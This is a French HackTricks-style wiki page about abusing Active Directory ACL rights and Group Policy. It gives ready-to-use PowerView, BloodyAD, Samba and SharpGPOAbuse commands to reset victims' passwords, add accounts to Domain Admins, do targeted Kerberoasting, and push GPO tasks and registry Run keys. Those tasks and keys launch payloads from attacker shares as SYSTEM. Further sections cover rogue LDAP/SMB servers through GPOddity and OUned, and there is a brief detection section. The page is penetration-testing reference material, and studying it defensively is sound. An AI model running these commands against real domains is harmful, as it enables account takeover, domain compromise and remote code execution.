# <span class="translation-source-anchor" id="abusing-active-directory-aclsaces"></span>Abus des ACL/ACE d’Active Directory

{{#include ../../../banners/hacktricks-training.md}}

**Cette page résume principalement les techniques présentées dans** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces) **et** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)**. Pour plus de détails, consultez les articles originaux.**<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## BadSuccessor


{{#ref}}
BadSuccessor.md
{{#endref}}

Pour l’abus des ACL sur les objets supprimés et la réactivation des comptes, consultez [Réactivation via la corbeille Active Directory](../privileged-groups-and-token-privileges.md#reanimating-a-deleted-account-through-delegated-acls).

## <span class="translation-source-anchor" id="genericall-rights-on-user"></span>**Droits GenericAll sur un utilisateur**

Ce privilège donne à un attaquant le contrôle total sur le compte utilisateur ciblé. Une fois les droits `GenericAll` confirmés à l’aide de la commande `Get-ObjectAcl`, un attaquant peut :

- **Modifier le mot de passe de la cible** : avec `net user <username> <password> /domain`, l’attaquant peut réinitialiser le mot de passe de l’utilisateur.
- Sous Linux, vous pouvez faire la même chose via SAMR avec `net rpc` de Samba :<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Reset target user's password over SAMR from Linux
net rpc password <samAccountName> '<NewPass>' -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

- **Si le compte est désactivé, effacer l’indicateur UAC** : `GenericAll` permet de modifier `userAccountControl`. Sous Linux, BloodyAD peut supprimer l’indicateur `ACCOUNTDISABLE` :<sup>[[8]](#references)[[10]](#references)</sup>

```bash
bloodyAD --host <dc_fqdn> -d <domain> -u <user> -p '<pass>' remove uac <samAccountName> -f ACCOUNTDISABLE
```

- **Kerberoasting ciblé** : attribuez un SPN au compte utilisateur pour le rendre vulnérable au Kerberoasting, puis utilisez Rubeus et targetedKerberoast.py pour extraire les hachages du ticket-granting ticket (TGT) et tenter de les casser.

```bash
Set-DomainObject -Credential $creds -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}
.\Rubeus.exe kerberoast /user:<username> /nowrap
Set-DomainObject -Credential $creds -Identity <username> -Clear serviceprincipalname -Verbose
```

- **ASREPRoasting ciblé** : désactivez la préauthentification de l’utilisateur pour rendre son compte vulnérable à l’ASREPRoasting.

```bash
Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
```

- **Identifiants fantômes / lien d’identifiants de clé** : avec `GenericAll` sur un utilisateur, vous pouvez ajouter un identifiant basé sur un certificat et vous authentifier en son nom sans modifier son mot de passe. Voir :

{{#ref}}
shadow-credentials.md
{{#endref}}

## <span class="translation-source-anchor" id="genericall-rights-on-group"></span>**Droits GenericAll sur un groupe**

Ce privilège permet à un attaquant de manipuler les appartenances aux groupes s’il dispose des droits `GenericAll` sur un groupe tel que `Domain Admins`. Après avoir identifié le nom distinctif du groupe avec `Get-NetGroup`, l’attaquant peut :

- **S’ajouter au groupe Domain Admins** : cela peut se faire à l’aide de commandes directes ou de modules comme Active Directory ou PowerSploit.

```bash
net group "domain admins" spotless /add /domain
Add-ADGroupMember -Identity "domain admins" -Members spotless
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

- Sous Linux, vous pouvez également utiliser BloodyAD pour vous ajouter à des groupes arbitraires si vous disposez des droits GenericAll/Write sur leur appartenance. Si le groupe cible est imbriqué dans « Remote Management Users », vous obtiendrez immédiatement un accès WinRM aux hôtes qui reconnaissent ce groupe :<sup>[[8]](#references)</sup>

```bash
# Linux tooling example (BloodyAD) to add yourself to a target group
bloodyAD --host <dc-fqdn> -d <domain> -u <user> -p '<pass>' add groupMember "<Target Group>" <user>

# If the target group is member of "Remote Management Users", WinRM becomes available
netexec winrm <dc-fqdn> -u <user> -p '<pass>'
```

## <span class="translation-source-anchor" id="genericall--genericwrite--write-on-computeruser"></span>**GenericAll / GenericWrite / Write sur un ordinateur ou un utilisateur**

Détenir ces privilèges sur un objet ordinateur ou un compte utilisateur permet de :

- **Délégation Kerberos contrainte basée sur les ressources** : permet de prendre le contrôle d’un objet ordinateur.
- **Identifiants fantômes** : utilisez cette technique pour usurper l’identité d’un compte ordinateur ou utilisateur en exploitant les privilèges permettant de créer des identifiants fantômes.

## <span class="translation-source-anchor" id="moving-an-object-into-inherited-ou-permissions"></span>Déplacer un objet vers une OU dont les autorisations sont héritées

Un chemin d’attaque peut combiner **des droits de déplacement sur un compte** et **des droits d’écriture hérités d’une OU de destination**, même si aucun des principaux ne peut initialement modifier les attributs sensibles du compte. Vérifiez les autorisations de déplacement de l’objet source et le droit `CreateChild` sur la destination, déplacez l’objet, puis vérifiez à nouveau sa DACL effective. Par exemple, `Set-DomainObjectDN -Identity <user> -DestinationDN 'OU=<destination>,DC=<domain>,DC=<tld>'` de powerview.py déplace l’utilisateur ; un groupe contrôlé disposant du droit hérité `GenericWrite` sur cette OU peut ensuite ajouter un [identifiant d’accès furtif](shadow-credentials.md). Le déplacement ne crée pas, à lui seul, le droit hérité.<sup>[[18]](#references)</sup>

Si vous disposez du droit `GenericAll` sur une OU, mais qu’aucune ACE héritée adéquate n’est présente, `bloodyAD --host <dc> -d <domain> -k add genericAll 'OU=<destination>,DC=<domain>,DC=<tld>' <controlled-user>` peut en ajouter une pour ses descendants. Testez séparément le compte cible : **l’héritage est désactivé pour les comptes protégés par AdminSDHolder**, de sorte qu’une ACE sur une OU peut affecter les utilisateurs ordinaires sans effet sur un utilisateur protégé. Voir [AdminSDHolder et SDProp](../privileged-groups-and-token-privileges.md#adminsdholder-group).<sup>[[18]](#references)</sup>

Il existe une autre voie d’abus lorsqu’un script privilégié de nettoyage planifié choisit des OU en fonction d’ACE influencées par un attaquant, puis exécute `Set-ADObject -Clear adminCount` **et** `$acl.SetAccessRuleProtection($False, $False)` sur leurs descendants. Si vous pouvez modifier la DACL de l’OU, accordez au groupe examiné par le script l’ACE `ExtendedRight` ou `GenericAll` requise ; vérifiez séparément que vous pouvez déclencher la tâche. La tâche privilégiée peut alors rétablir l’héritage sur un compte précédemment protégé, ce qui permet à l’ACE de l’OU de s’appliquer. Confirmez le script exact, l’autorisation de déclenchement et la DACL résultante ; effacer `adminCount` ne réactive pas à lui seul l’héritage, et SDProp peut à nouveau protéger les comptes qui restent dans des groupes protégés.<sup>[[18]](#references)</sup>

## <span class="translation-source-anchor" id="writeproperty-on-group"></span>**WriteProperty sur un groupe**

Si un utilisateur dispose de droits `WriteProperty` sur tous les objets d’un groupe spécifique (par exemple, `Domain Admins`), il peut :

- **S’ajouter au groupe Domain Admins** : en combinant les commandes `net user` et `Add-NetGroupUser`, cette méthode permet une élévation des privilèges au sein du domaine.

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="self-self-membership-on-group"></span>**Self (appartenance à soi-même) sur un groupe**

Ce privilège permet aux attaquants de s’ajouter à des groupes spécifiques, tels que `Domain Admins`, à l’aide de commandes qui modifient directement l’appartenance aux groupes. La séquence de commandes suivante permet de s’y ajouter :

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="writeproperty-self-membership"></span>**WriteProperty (appartenance à soi-même)**

Privilège similaire, il permet aux attaquants de s’ajouter directement à des groupes en modifiant les propriétés de ceux-ci, s’ils disposent du droit `WriteProperty` sur ces groupes. Ce privilège peut être vérifié et exploité à l’aide de :

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
net group "domain admins" spotless /add /domain
```

## **ForceChangePassword**

Le droit `ExtendedRight` sur un utilisateur, pour `User-Force-Change-Password`, permet de réinitialiser son mot de passe sans connaître le mot de passe actuel. La vérification et l’exploitation de ce droit peuvent se faire avec PowerShell ou d’autres outils en ligne de commande. Plusieurs méthodes permettent de réinitialiser le mot de passe d’un utilisateur, notamment des sessions interactives et des commandes sur une seule ligne pour les environnements non interactifs. Les commandes vont de simples instructions PowerShell à l’utilisation de `rpcclient` sous Linux, ce qui illustre la diversité des vecteurs d’attaque.

```bash
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainUserPassword -Identity delegate -Verbose
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```bash
rpcclient -U KnownUsername 10.10.10.192
> setuserinfo2 UsernameChange 23 'ComplexP4ssw0rd!'
```

## <span class="translation-source-anchor" id="writeowner-on-group"></span>**WriteOwner sur un groupe**

Si un attaquant découvre qu’il dispose du droit `WriteOwner` sur un groupe, il peut s’en attribuer la propriété. Cela a un impact particulièrement important lorsque le groupe en question est `Domain Admins`, car le changement de propriétaire permet un contrôle plus étendu des attributs et de l’appartenance au groupe. Le processus consiste à identifier le bon objet avec `Get-ObjectAcl`, puis à utiliser `Set-DomainObjectOwner` pour modifier le propriétaire, par SID ou par nom.

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
Set-DomainObjectOwner -Identity Herman -OwnerIdentity nico
```

## <span class="translation-source-anchor" id="genericwrite-on-user"></span>**GenericWrite sur un utilisateur**

Cette autorisation permet à un attaquant de modifier les propriétés d’un utilisateur. Plus précisément, avec un accès `GenericWrite`, l’attaquant peut modifier le chemin du script d’ouverture de session d’un utilisateur afin d’exécuter un script malveillant lors de sa connexion. Pour ce faire, il utilise la commande `Set-ADObject` afin de mettre à jour la propriété `scriptpath` de l’utilisateur cible pour qu’elle pointe vers le script de l’attaquant.

```bash
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
```

Une ACE `WriteProperty` plus ciblée, limitée à l’[attribut `scriptPath` de l’utilisateur](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada3/c640630e-23ff-44e7-886f-16df9574039e), peut suffire ; `GenericWrite` n’est pas nécessaire. Associez ce droit sur l’attribut à un script modifiable dans l’arborescence `SYSVOL\<domain>\scripts` ou `NETLOGON` du domaine, puis évaluez si l’utilisateur cible est susceptible de se connecter et d’accéder au script. Le script s’exécute dans le contexte de cet utilisateur lors de sa connexion. Examinez séparément les ACL effectives d’AD et des fichiers/partages ; une ACE Allow correspondante ou un répertoire modifiable ne suffit pas à établir le chemin complet.

## <span class="translation-source-anchor" id="genericwrite-on-group"></span>**GenericWrite sur un groupe**

Avec ce privilège, les attaquants peuvent manipuler l’appartenance aux groupes, par exemple en s’ajoutant eux-mêmes ou en ajoutant d’autres utilisateurs à des groupes spécifiques. Cette opération consiste à créer un objet d’identification, à l’utiliser pour ajouter ou supprimer des utilisateurs d’un groupe, puis à vérifier les modifications d’appartenance à l’aide de commandes PowerShell.

```bash
$pwd = ConvertTo-SecureString 'JustAWeirdPwd!$' -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential('DOMAIN\username', $pwd)
Add-DomainGroupMember -Credential $creds -Identity 'Group Name' -Members 'username' -Verbose
Get-DomainGroupMember -Identity "Group Name" | Select MemberName
Remove-DomainGroupMember -Credential $creds -Identity "Group Name" -Members 'username' -Verbose
```

- Sous Linux, `net` de Samba peut ajouter ou supprimer des membres si vous disposez de `GenericWrite` sur le groupe (utile lorsque PowerShell/RSAT ne sont pas disponibles) :<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Add yourself to the target group via SAMR
net rpc group addmem "<Group Name>" <user> -U <domain>/<user>%'<pass>' -S <dc_fqdn>
# Verify current members
net rpc group members "<Group Name>" -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

## **WriteDACL + WriteOwner**

Être propriétaire d’un objet AD et disposer de privilèges `WriteDACL` sur celui-ci permet à un attaquant de s’octroyer des privilèges `GenericAll` sur l’objet. Cela s’effectue par manipulation d’ADSI, ce qui permet de contrôler entièrement l’objet et de modifier ses appartenances aux groupes. Malgré cela, des limitations existent lorsqu’on tente d’exploiter ces privilèges à l’aide des applets de commande `Set-Acl` / `Get-Acl` du module Active Directory.<sup>[[4]](#references)[[7]](#references)</sup>

```bash
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
```

### <span class="translation-source-anchor" id="writedaclwriteowner-quick-takeover-powerview"></span>Prise de contrôle rapide avec WriteDACL/WriteOwner (PowerView)

Lorsque vous disposez de `WriteOwner` et de `WriteDacl` sur un utilisateur ou un compte de service, vous pouvez en prendre le contrôle complet et réinitialiser son mot de passe avec PowerView sans connaître l’ancien mot de passe :

```powershell
# Load PowerView
. .\PowerView.ps1

# Grant yourself full control over the target object (adds GenericAll in the DACL)
Add-DomainObjectAcl -Rights All -TargetIdentity <TargetUserOrDN> -PrincipalIdentity <YouOrYourGroup> -Verbose

# Set a new password for the target principal
$cred = ConvertTo-SecureString 'P@ssw0rd!2025#' -AsPlainText -Force
Set-DomainUserPassword -Identity <TargetUser> -AccountPassword $cred -Verbose
```

Notes:
- Vous devrez peut-être d’abord vous attribuer la propriété si vous ne disposez que de `WriteOwner` :

```powershell
Set-DomainObjectOwner -Identity <TargetUser> -OwnerIdentity <You>
```

- Après la réinitialisation du mot de passe, validez l’accès avec n’importe quel protocole (SMB/LDAP/RDP/WinRM).

## <span class="translation-source-anchor" id="replication-on-the-domain-dcsync"></span>**Réplication sur le domaine (DCSync)**

L’attaque DCSync exploite des autorisations de réplication spécifiques sur le domaine pour imiter un contrôleur de domaine et synchroniser des données, notamment les identifiants des utilisateurs. Cette technique puissante nécessite des autorisations telles que `DS-Replication-Get-Changes`, permettant aux attaquants d’extraire des informations sensibles de l’environnement AD sans accès direct à un contrôleur de domaine.<sup>[[5]](#references)</sup> [**En savoir plus sur l’attaque DCSync ici.**](../dcsync.md)

## Délégation GPO <a href="#gpo-delegation" id="gpo-delegation"></a>

### <span class="translation-source-anchor" id="gpo-delegation-1"></span>Délégation GPO

L’accès délégué à la gestion des objets de stratégie de groupe (GPO) peut présenter des risques importants pour la sécurité. Par exemple, si un utilisateur tel que `offense\spotless` se voit déléguer des droits de gestion des GPO, il peut disposer de privilèges tels que **WriteProperty**, **WriteDacl** et **WriteOwner**. Ces autorisations peuvent être détournées à des fins malveillantes, comme l’a identifié PowerView : `bash Get-ObjectAcl -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-gpo-permissions"></span>Énumérer les autorisations des GPO

Pour identifier les GPO mal configurées, il est possible d’enchaîner les cmdlets de PowerSploit. Cela permet de découvrir les GPO qu’un utilisateur donné est autorisé à gérer : `powershell Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`

**Ordinateurs auxquels une stratégie donnée est appliquée** : il est possible de déterminer à quels ordinateurs une GPO particulière s’applique, afin de mieux comprendre l’étendue de l’impact potentiel. `powershell Get-NetOU -GUID "{DDC640FF-634A-4442-BC2E-C05EED132F0C}" | % {Get-NetComputer -ADSpath $_}`

**Stratégies appliquées à un ordinateur donné** : pour voir quelles stratégies sont appliquées à un ordinateur particulier, des commandes telles que `Get-DomainGPO` peuvent être utilisées.

**UO auxquelles une stratégie donnée est appliquée** : il est possible d’identifier les unités organisationnelles (UO) concernées par une stratégie donnée à l’aide de `Get-DomainOU`.

Vous pouvez également utiliser l’outil [**GPOHound**](https://github.com/cogiceo/GPOHound) pour énumérer les GPO et y trouver des problèmes.

### <span class="translation-source-anchor" id="abuse-gpo---new-gpoimmediatetask"></span>Abuser d’une GPO - New-GPOImmediateTask

Les GPO mal configurées peuvent être exploitées pour exécuter du code, par exemple en créant une tâche planifiée immédiate. Cela peut servir à ajouter un utilisateur au groupe des administrateurs locaux sur les machines concernées, ce qui augmente considérablement ses privilèges :

```bash
New-GPOImmediateTask -TaskName evilTask -Command cmd -CommandArguments "/c net localgroup administrators spotless /add" -GPODisplayName "Misconfigured Policy" -Verbose -Force
```

### <span class="translation-source-anchor" id="grouppolicy-module---abuse-gpo"></span>Module GroupPolicy - Abuser d’une GPO

S’il est installé, le module GroupPolicy permet de créer et de lier de nouvelles GPO, ainsi que de définir des préférences, telles que des valeurs de registre, afin d’exécuter des portes dérobées sur les ordinateurs concernés. Cette méthode nécessite une mise à jour de la GPO et la connexion d’un utilisateur à l’ordinateur pour que le code s’exécute :

```bash
New-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=dev,DC=domain,DC=io"
Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "%COMSPEC% /b /c start /b /min \\dc-2\software\pivot.exe" -Type ExpandString
```

### <span class="translation-source-anchor" id="sharpgpoabuse---abuse-gpo"></span>SharpGPOAbuse - Abuser d’une GPO

SharpGPOAbuse permet d’abuser des GPO existantes en y ajoutant des tâches ou en modifiant leurs paramètres, sans avoir à créer de nouvelles GPO. Cet outil nécessite de modifier des GPO existantes ou d’utiliser les outils RSAT pour en créer de nouvelles avant d’appliquer les modifications :

```bash
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Install Updates" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c \\dc-2\software\pivot.exe" --GPOName "PowerShell Logging"
```

### <span class="translation-source-anchor" id="force-policy-update"></span>Forcer la mise à jour des stratégies

Les GPO sont généralement mises à jour toutes les 90 minutes environ. Pour accélérer ce processus, notamment après avoir apporté une modification, la commande `gpupdate /force` peut être exécutée sur l’ordinateur cible afin de forcer une mise à jour immédiate des stratégies. Cette commande garantit que toutes les modifications apportées aux GPO sont appliquées sans attendre le prochain cycle de mise à jour automatique.

### <span class="translation-source-anchor" id="under-the-hood"></span>Dans les coulisses

L’inspection des tâches planifiées d’une GPO donnée, telle que `Misconfigured Policy`, permet de confirmer l’ajout de tâches comme `evilTask`. Ces tâches sont créées au moyen de scripts ou d’outils en ligne de commande destinés à modifier le comportement du système ou à élever les privilèges.

La structure de la tâche, telle qu’elle apparaît dans le fichier de configuration XML généré par `New-GPOImmediateTask`, précise les détails de la tâche planifiée, notamment la commande à exécuter et ses déclencheurs. Ce fichier montre comment les tâches planifiées sont définies et gérées dans les GPO, et fournit une méthode pour exécuter des commandes ou des scripts arbitraires dans le cadre de l’application des stratégies.

### <span class="translation-source-anchor" id="users-and-groups"></span>Utilisateurs et groupes

Les GPO permettent également de manipuler l’appartenance des utilisateurs et des groupes sur les systèmes cibles. En modifiant directement les fichiers de stratégie « Utilisateurs et groupes », les attaquants peuvent ajouter des utilisateurs à des groupes privilégiés, comme le groupe local `administrators`. Cela est possible en déléguant les autorisations de gestion des GPO, ce qui permet de modifier les fichiers de stratégie pour ajouter de nouveaux utilisateurs ou changer les appartenances aux groupes.

Le fichier de configuration XML « Utilisateurs et groupes » décrit la mise en œuvre de ces changements. En ajoutant des entrées à ce fichier, des privilèges élevés peuvent être accordés à des utilisateurs précis sur les systèmes concernés. Cette méthode permet d’élever directement les privilèges en manipulant les GPO.

Pour les paramètres de sécurité tels que l’appartenance aux groupes locaux et les droits des utilisateurs, examinez également le modèle GPO appliqué à l’emplacement `Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf` ainsi que la liste de contrôle d’accès du répertoire `SecEdit`. Un répertoire ou un fichier accessible en écriture constitue une piste à examiner : l’accès effectif au partage SYSVOL, les refus et les ACL héritées, les autorisations du conteneur de stratégie de groupe, la portée de la stratégie et son actualisation par le client déterminent si une modification peut prendre effet. L’appartenance à un groupe nommé « GPO Managers » ne confère pas à elle seule de droits de modification. [Microsoft documente ce chemin de modèle ainsi que la distinction entre le conteneur et le modèle de stratégie de groupe.](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/a600273b-75fc-4ce7-a1a3-ae221e102e91)

En outre, d’autres méthodes d’exécution de code ou de maintien de la persistance peuvent être envisagées, comme l’utilisation de scripts d’ouverture et de fermeture de session, la modification de clés de registre pour lancer automatiquement des programmes, l’installation de logiciels via des fichiers .msi ou la modification de configurations de services. Ces techniques offrent divers moyens de maintenir l’accès aux systèmes cibles et de les contrôler en exploitant les GPO.

### <span class="translation-source-anchor" id="redirecting-gpcgpt-retrieval-to-authenticated-rogue-services"></span>Rediriger la récupération des GPC/GPT vers des services malveillants authentifiés

Une GPO se compose d’un **conteneur de stratégie de groupe (GPC)** LDAP contenant des métadonnées et d’un **modèle de stratégie de groupe (GPT)** hébergé sur SMB, qui contient les fichiers de stratégie. Lors de l’actualisation, le client suit le `gPLink` du conteneur, lit le GPC référencé et son `gPCFileSysPath`, puis télécharge le GPT depuis ce chemin UNC. Par conséquent, un accès en écriture au GPC lui-même ou au `gPLink` d’une unité d’organisation, d’un site ou d’un domaine peut être détourné pour déclencher le traitement de stratégies avec des privilèges élevés.<sup>[[12]](#references)[[13]](#references)[[14]](#references)[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gpcfilesyspath-poisoning-with-gpoddity"></span>Empoisonnement de `gPCFileSysPath` avec GPOddity

Si le principal contrôlé peut écrire dans le GPC cible (directement ou via un **relais NTLM vers LDAP**), remplacez `gPCFileSysPath` par un chemin UNC hébergé par l’attaquant. [GPOddity](https://github.com/synacktiv/GPOddity) automatise la modification LDAP et héberge un GPT malveillant contenant des fichiers de stratégie basés sur des modules ou une tâche immédiate que le client de stratégie de groupe exécute en tant que `NT AUTHORITY\SYSTEM`.<sup>[[12]](#references)[[15]](#references)[[16]](#references)</sup>

Un partage SMB anonyme ou ne nécessitant pas d’identifiants n’est pas suffisant avec les clients Windows actuels : SMB Secure Negotiate exige la preuve que l’authentification a réussi. Le service malveillant doit donc valider l’identité du domaine, dériver la clé de session SMB et signer correctement ses réponses. En mode intégré, configurez GPOddity avec un compte d’ordinateur contrôlé et sa clé de service, puis choisissez une charge utile côté ordinateur ou côté utilisateur dans la section `[COMMANDS]`.<sup>[[15]](#references)[[16]](#references)</sup>

```ini
[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=<attacker_ip>
smb-nt=<machine_nt_hash>
smb-share=gpoddity
smb-iface=eth0
```

```bash
python3 gpoddity.py --config config.ini -v
```

**Cas particulier des GPO utilisateur :** après MS16-072, Windows crée toujours deux sessions SMB2 dans la **même connexion TCP** : la session utilisateur lit `GPT.INI`, puis la session du compte d’ordinateur lit la configuration effective, par exemple `ScheduledTasks.xml`. Un serveur malveillant doit donc indexer l’état d’authentification, les clés de session et les clés de signature par `SessionId` SMB2, et non uniquement par socket. La version dérivée de Scapy intégrée à GPOddity/OUned implémente ce mécanisme au moyen de `SMBStreamSocketMultiplexing` et d’un `SMBServer` prenant en charge le multiplexage. Les serveurs Impacket/Scapy à session unique réutilisent sinon le mauvais état de signature et échouent avec les stratégies utilisateur.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gplink-poisoning-with-ouned"></span>Empoisonnement de `gPLink` avec OUned

Avec `WriteGPLink`, `GenericWrite` ou un contrôle équivalent sur une unité d’organisation, un site ou un domaine, un attaquant peut ajouter un lien dont le nom distinctif GPC est hébergé par un serveur LDAP contrôlé par l’attaquant. Cette technique a été présentée à l’origine par Petros Koutroumpis ; [OUned](https://github.com/synacktiv/OUned) automatise l’écriture LDAP et la chaîne GPC/GPT malveillante.<sup>[[13]](#references)[[14]](#references)[[17]](#references)</sup>

```text
[LDAP://cn={7B7D6B23-26F8-4E4B-AF23-F9B9005167F6},cn=policies,cn=system,DC=attacker,DC=corp,DC=com;0]
```

La victime s’authentifie d’abord auprès du service LDAP malveillant et reçoit un GPC dont `gPCFileSysPath` pointe vers le service SMB malveillant ; elle s’authentifie ensuite auprès de SMB et applique le GPT fourni. OUned a donc besoin d’un compte doté d’un SPN LDAP, d’un compte machine avec un SPN HOST pour SMB (le même compte machine peut remplir les deux rôles), ainsi que d’une résolution DNS ou d’une redirection inverse qui achemine les ports 389 et 445 vers l’hôte de l’opérateur.<sup>[[15]](#references)[[17]](#references)</sup>

```bash
python3 OUned.py --config config.ini -v
```

Le serveur LDAP Scapy intégré à OUned valide Kerberos/SPNEGO à l’aide de la véritable clé du service contrôlé et fournit des données GPC arbitraires à partir de JSON. La clé JSON vide représente rootDSE, les préfixes `base64:` désignent des valeurs binaires, et le serveur prend en charge les opérations d’ajout, de suppression, de modification et de recherche, ainsi que les recherches `BASE`, `LEVEL` et `SUBTREE` ; il peut négocier l’absence de protection, l’intégrité ou la confidentialité. Le service peut ainsi être réutilisé lorsqu’un autre composant Windows suit une référence LDAP contrôlée par un attaquant, mais exige une authentification LDAP.<sup>[[15]](#references)</sup>

Ne partez pas du principe que la synchronisation du mot de passe d’un compte dans un domaine factice reproduit toutes les clés Kerberos : RC4 est dérivé du mot de passe, tandis que la fonction de dérivation de clé AES utilise également un sel dérivé du nom d’hôte et du domaine du principal. Fournir à `KerberosSSP` la véritable clé AES du compte évite de forcer l’utilisation de RC4 au moyen d’une modification détectable de `msDS-SupportedEncryptionTypes`, attribut du compte machine que celui-ci peut modifier lui-même.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-pivots"></span>Pistes de détection

Mettez en corrélation les modifications de `gPCFileSysPath` ou de `gPLink` avec les changements de version des GPO et l’apparition de nouveaux fichiers XML de tâches immédiates/planifiées. Examinez les liens vers des contextes de nommage inattendus, les hôtes UNC en dehors de l’ensemble DC/SYSVOL approuvé, les enregistrements DNS redirigeant les noms des comptes machine, les tickets de service LDAP/CIFS pour des comptes machine inhabituels, et les modifications de `msDS-SupportedEncryptionTypes` qui activent RC4.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-site-gpo-linking-from-a-child-dc"></span>Liaison d’une GPO de site interdomaines depuis un contrôleur de domaine enfant

Les objets de site AD se trouvent dans le contexte de nommage Configuration de la forêt entière, et non dans une unité d’organisation de domaine. Si vous contrôlez **SYSTEM sur un contrôleur de domaine enfant inscriptible**, vous pouvez modifier le `gPLink` d’un site via la réplique locale Configuration de ce contrôleur. Une GPO hébergée dans le domaine enfant peut alors atteindre les ordinateurs des autres domaines présents sur le site, y compris un contrôleur de domaine racine. Cela ne dépend pas de l’injection de SID à travers la relation d’approbation. Il s’agit d’un cas distinct de celui où l’on dispose d’une ACE `WriteGPLink` déléguée sur le site : le jeton d’un administrateur du domaine enfant ne constitue pas à lui seul le contexte de sécurité requis.<sup>[[19]](#references)[[20]](#references)</sup>

Identifiez le site du contrôleur de domaine cible avec `Get-ADDomainController -Filter * -Server root.example | Select-Object HostName,Site`.<sup>[[23]](#references)</sup> Préparez une GPO du domaine enfant comportant une action **côté ordinateur** , comme la tâche immédiate décrite [plus haut](#abuse-gpo---new-gpoimmediatetask). GroupPolicyBackdoor peut injecter une tâche assortie d’un filtre sur le nom de l’ordinateur, limitant ainsi les hôtes du site qui l’exécutent.<sup>[[20]](#references)[[22]](#references)</sup> Vérifiez que l’ordinateur cible dispose des autorisations **Lecture** et **Appliquer la stratégie de groupe** sur la GPO du domaine enfant et qu’il peut accéder à son GPC/GPT via LDAP et SMB.<sup>[[20]](#references)[[24]](#references)</sup>

Depuis un shell exécuté en tant que SYSTEM **sur le contrôleur de domaine enfant**, spécifiez ce même contrôleur avec `New-GPLink` au moyen de `-Server`. Sans cette substitution, l’applet de commande peut contacter un autre contrôleur de domaine, sur lequel le SID SYSTEM local du contrôleur enfant ne confère aucun droit d’écriture sur le site. Spécifiez `-Domain` afin que l’applet de commande localise la GPO dans le domaine enfant.<sup>[[19]](#references)[[21]](#references)</sup>

```powershell
$siteDN = 'CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=root,DC=example'
New-GPLink -Name 'Controlled-Child-GPO' -Target $siteDN -Domain child.root.example -Server child-dc.child.root.example
Get-ADObject -Identity $siteDN -Server child-dc.child.root.example -Properties gPLink | Select-Object -ExpandProperty gPLink
```

Attendez la réplication de la partition Configuration et l’actualisation de la stratégie, puis vérifiez la **stratégie résultante sur le contrôleur de domaine cible**, et pas seulement la valeur de `gPLink`. Le chemin échoue si la cible ne peut pas accéder à l’objet de stratégie de groupe (GPO) du domaine enfant ou si elle est filtrée. Pour le contexte des frontières d’approbation, consultez [l’élévation de privilèges dans une forêt](../#exploit-writeable-configuration-nc).<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="writegplink--unc-path-hijacking-arp-spoofing"></span>WriteGPLink + détournement de chemin UNC (usurpation ARP)

